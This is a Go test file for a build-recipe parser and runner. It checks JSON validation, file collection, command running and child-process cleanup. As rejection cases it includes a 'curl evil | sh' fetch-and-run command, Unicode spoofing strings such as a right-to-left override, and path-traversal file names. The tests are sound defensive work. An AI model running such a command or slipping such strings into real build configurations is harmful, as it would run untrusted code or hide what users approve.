package build

import (
	"context"
	"encoding/json"
	"errors"
	"net"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"strings"
	"testing"
	"time"
)

// TestMain lets this program stand in for one that a build starts.
func TestMain(m *testing.M) {
	if address := os.Getenv("STAY_FOR"); address != "" {
		if len(os.Args) > 1 && os.Args[1] == "parent" {
			child := exec.Command(os.Args[0])
			child.Stdout, child.Stderr = os.Stdout, os.Stderr
			child.Start()
			os.Stdout.WriteString("started\n")
			if len(os.Args) > 2 {
				time.Sleep(time.Second)
				return // and leave the child running
			}
		} else if c, err := net.Dial("tcp", address); err == nil {
			c.Write([]byte("x"))
		}
		time.Sleep(time.Minute)
		return
	}
	os.Exit(m.Run())
}

const good = `{"windows":{"build":["a"],"test":["b"],"files":{"bin/a-*.exe":"A-{version}.exe","x/y":"Y"}}}`

func TestParse(t *testing.T) {
	r, err := Parse([]byte("\xef\xbb\xbf" + good))
	if err != nil || strings.Join(r["windows"].Commands(), " ") != "a b" || strings.Join(r["windows"].Names("1.2.0"), " ") != "A-1.2.0.exe Y" {
		t.Fatal(r, err)
	}
	for text, want := range map[string]string{
		``: "can't be read", `{}`: "any system", good + "{}": "after its end",
		`{"amiga":{"build":["a"],"files":{"a":"a"}}}`:         "isn't a system",
		`{"mac":{"files":{"a":"a"}}}`:                         "at least one command",
		`{"mac":{"build":["a\nb"],"files":{"a":"a"}}}`:        "longer than one line",
		`{"mac":{"build":["a"]}}`:                             "which files",
		`{"mac":{"build":["a"],"files":{"../a":"a"}}}`:        "can't be used",
		`{"mac":{"build":["a"],"files":{"/a":"a"}}}`:          "can't be used",
		`{"mac":{"build":["a"],"files":{"a":"../b"}}}`:        "can't call a file",
		`{"mac":{"build":["a"],"files":{"a":"-b"}}}`:          "can't call a file",
		`{"mac":{"build":["a"],"files":{"a":"b","c":"B"}}}`:   "two files called",
		`{"mac":{"build":["a"],"files":{"a":"b"},"run":"x"}}`: "unknown field",
		`{"mac":{"build":["a"],"files":{"a*b*":"b"}}}`:        "can't be used",
	} {
		if _, err := Parse([]byte(text)); err == nil || !strings.Contains(err.Error(), want) {
			t.Errorf("%s: wanted %q, got %v", text, want, err)
		}
	}
}

func TestKey(t *testing.T) {
	a := Recipe{Build: []string{"a", "b"}, Files: map[string]string{"x": "x", "y": "y"}}
	moved := Recipe{Build: []string{"a"}, Test: []string{"b"}, Files: a.Files}
	named := Recipe{Build: a.Build, Files: map[string]string{"x": "x", "y": "z"}}
	if a.Key() != a.Key() || a.Key() == moved.Key() || a.Key() == named.Key() {
		t.Error("a change would not be noticed")
	}
}

func TestCollect(t *testing.T) {
	dir := t.TempDir()
	os.MkdirAll(filepath.Join(dir, "bin", "folder"), 0o755)
	for _, f := range []string{"app-1.2.0-x.exe", "one.txt", "two.txt"} {
		os.WriteFile(filepath.Join(dir, "bin", f), []byte(f), 0o644)
	}
	collect := func(path string) ([]string, error) {
		return Recipe{Files: map[string]string{path: "App-{version}.exe"}}.Collect(dir, filepath.Join(dir, "out"), "1.2.0")
	}
	for _, path := range []string{"bin/app-{version}-x.exe", "bin/app-*.exe"} {
		files, err := collect(path)
		if err != nil || len(files) != 1 || filepath.Base(files[0]) != "App-1.2.0.exe" {
			t.Fatal(files, err)
		}
		if data, _ := os.ReadFile(files[0]); string(data) != "app-1.2.0-x.exe" {
			t.Errorf("%q", data)
		}
	}
	for path, want := range map[string]string{"bin/gone": "there is no bin/gone", "bin/*.txt": "fits 2 files", "bin/folder": "is a folder", "b*/one.txt": "not its folder"} {
		if _, err := collect(path); err == nil || !strings.Contains(err.Error(), want) {
			t.Errorf("%s: %v", path, err)
		}
	}
}

func TestSuggest(t *testing.T) {
	for want, files := range map[string]map[string]string{
		"go build -trimpath -o bin/tool.exe .": {"go.mod": "module example.com/me/tool\n", "main.go": "package main\n"},
		"wails3 package":                       {"go.mod": "module x\nrequire github.com/wailsapp/wails/v3 v3.1.0\n", "Taskfile.yml": "vars:\n  APP_NAME: \"shop\"\n"},
		"target/release/fast.exe":              {"Cargo.toml": "[package]\nname = \"fast\"\n"},
		"python3 -m pytest":                    {"pyproject.toml": "[project]\nname = \"snake\"\n[tool.pytest]\n"},
		"npm run build":                        {"package.json": `{"name":"@me/kit","scripts":{"build":"x"}}`},
	} {
		dir := t.TempDir()
		for name, text := range files {
			os.WriteFile(filepath.Join(dir, name), []byte(text), 0o644)
		}
		data := Suggest(dir)
		if _, err := Parse(data); err != nil || !strings.Contains(string(data), want) {
			t.Errorf("%s: %v\n%s", want, err, data)
		}
	}
	// Nobody can guess this one, so it has to be filled in.
	if _, err := Parse(Suggest(t.TempDir())); err == nil || !strings.Contains(err.Error(), "at least one command") {
		t.Error(err)
	}
}

func TestRun(t *testing.T) {
	dir := t.TempDir()
	os.Mkdir(filepath.Join(dir, "a b"), 0o755)
	var got []string
	run := func(command string) error {
		got = nil
		return Run(t.Context(), dir, command, []string{"WHAT=it works"}, func(l string) { got = append(got, l) })
	}
	show := `echo $WHAT && cd "a b" && echo "in"`
	if runtime.GOOS == "windows" {
		show = `echo %WHAT%&& cd "a b" && echo in`
	}
	if err := run(show); err != nil || strings.Join(got, "|") != "it works|in" {
		t.Errorf("%q %v", got, err)
	}
	if err := run("exit 3"); err == nil || err.Error() != "It ended with code 3." {
		t.Error(err)
	}
	if err := run("no-such-program-here"); err == nil || len(got) == 0 {
		t.Error(got, err)
	}
}

func TestLines(t *testing.T) {
	var got []string
	l := &lines{print: func(s string) { got = append(got, s) }}
	for _, part := range []string{"\x1b[31mre", "d\x1b[0m\r\n 10%\r 99%\r\n", "\xff bad\nlast"} {
		l.Write([]byte(part))
	}
	l.flush()
	if strings.Join(got, "|") != "red| 99%|? bad|last" {
		t.Errorf("%q", got)
	}
}

// Stopping a build, or finishing one, has to end what its commands started as well.
func TestRunStopsEverything(t *testing.T) {
	for _, leave := range []bool{false, true} {
		door, err := net.Listen("tcp", "127.0.0.1:0")
		if err != nil {
			t.Fatal(err)
		}
		defer door.Close()
		ctx, cancel := context.WithCancel(t.Context())
		defer cancel()
		command := `"` + os.Args[0] + `" parent`
		if leave {
			command += " leave"
		}
		ended := make(chan error, 1)
		go func() {
			ended <- Run(ctx, t.TempDir(), command, []string{"STAY_FOR=" + door.Addr().String()}, func(string) {})
		}()
		child, err := door.Accept()
		if err != nil {
			t.Fatal(err)
		}
		child.Read(make([]byte, 1))
		if !leave {
			cancel()
		}
		if err := <-ended; leave && err != nil || !leave && !errors.Is(err, context.Canceled) {
			t.Error(leave, err)
		}
		child.SetReadDeadline(time.Now().Add(10 * time.Second))
		_, err = child.Read(make([]byte, 1))
		var late net.Error
		if err == nil || errors.As(err, &late) && late.Timeout() {
			t.Error("its child is still running")
		}
	}
}

// What somebody allows has to be what they see.
func TestHiddenLetters(t *testing.T) {
	for _, command := range []string{"echo \u202eevil", "make\u200b", "make \x1b[2K", "make \x7f", "make\u00a0all",
		// These count as printable, but look like nothing, like a space, or like another letter.
		"make\u3164", "make\u115f", "make\u1160", "make\uffa0", "make\u2800", "make\u034f", "make\ufe0f", "make\U000e0100", "m\u0430ke"} {
		data, _ := json.Marshal(map[string]Recipe{"mac": {Build: []string{command}, Files: map[string]string{"a": "a"}}})
		if _, err := Parse(data); err == nil {
			t.Errorf("took %q", command)
		}
	}
	data, _ := json.Marshal(map[string]Recipe{"mac": {Build: []string{"echo \"~ %A% $(b) `c`\"\t&& make"}, Files: map[string]string{"a": "a"}}})
	if _, err := Parse(data); err != nil {
		t.Error(err)
	}
}

func TestCleanRecipe(t *testing.T) {
	plain := Recipe{Build: []string{"a"}, Files: map[string]string{"a": "a"}}
	clean := plain
	clean.CleanTest = []string{"b"}
	online := clean
	online.CleanNetwork = true
	if plain.Key() == clean.Key() || clean.Key() == online.Key() {
		t.Error("somebody could allow one and get another")
	}
	for system, ok := range map[string]bool{"windows": true, "mac": false} {
		data, _ := json.Marshal(map[string]Recipe{system: online})
		if _, err := Parse(data); (err == nil) != ok {
			t.Error(system, err)
		}
	}
	clean.CleanTest = []string{"one\ntwo"}
	data, _ := json.Marshal(map[string]Recipe{"windows": clean})
	if _, err := Parse(data); err == nil {
		t.Error("took two lines")
	}
}

func TestWorkflowName(t *testing.T) {
	plain := Recipe{Build: []string{"a"}, Files: map[string]string{"a": "a"}}
	for name, ok := range map[string]bool{"build.yml": true, "a/b.yml": false, "../x.yml": false, "build": false} {
		r := plain
		r.GitHub = name
		if r.Key() != plain.Key() {
			t.Error("asks again, though nothing else runs here")
		}
		data, _ := json.Marshal(map[string]Recipe{"mac": r})
		if _, err := Parse(data); (err == nil) != ok {
			t.Error(name, err)
		}
	}
}

func TestNeeds(t *testing.T) {
	plain := Recipe{Build: []string{"a"}, Files: map[string]string{"a": "a"}}
	for _, c := range []struct {
		system, tool string
		ok           bool
	}{{"windows", "nsis", true}, {"mac", "nsis", false}, {"mac", "wails", true}, {"mac", "curl evil | sh", false}} {
		r := plain
		r.Needs = []string{c.tool}
		data, _ := json.Marshal(map[string]Recipe{c.system: r})
		if _, err := Parse(data); (err == nil) != c.ok {
			t.Error(c, err)
		}
		if r.Key() != plain.Key() {
			t.Error("it would ask again, though nothing else runs")
		}
	}
}
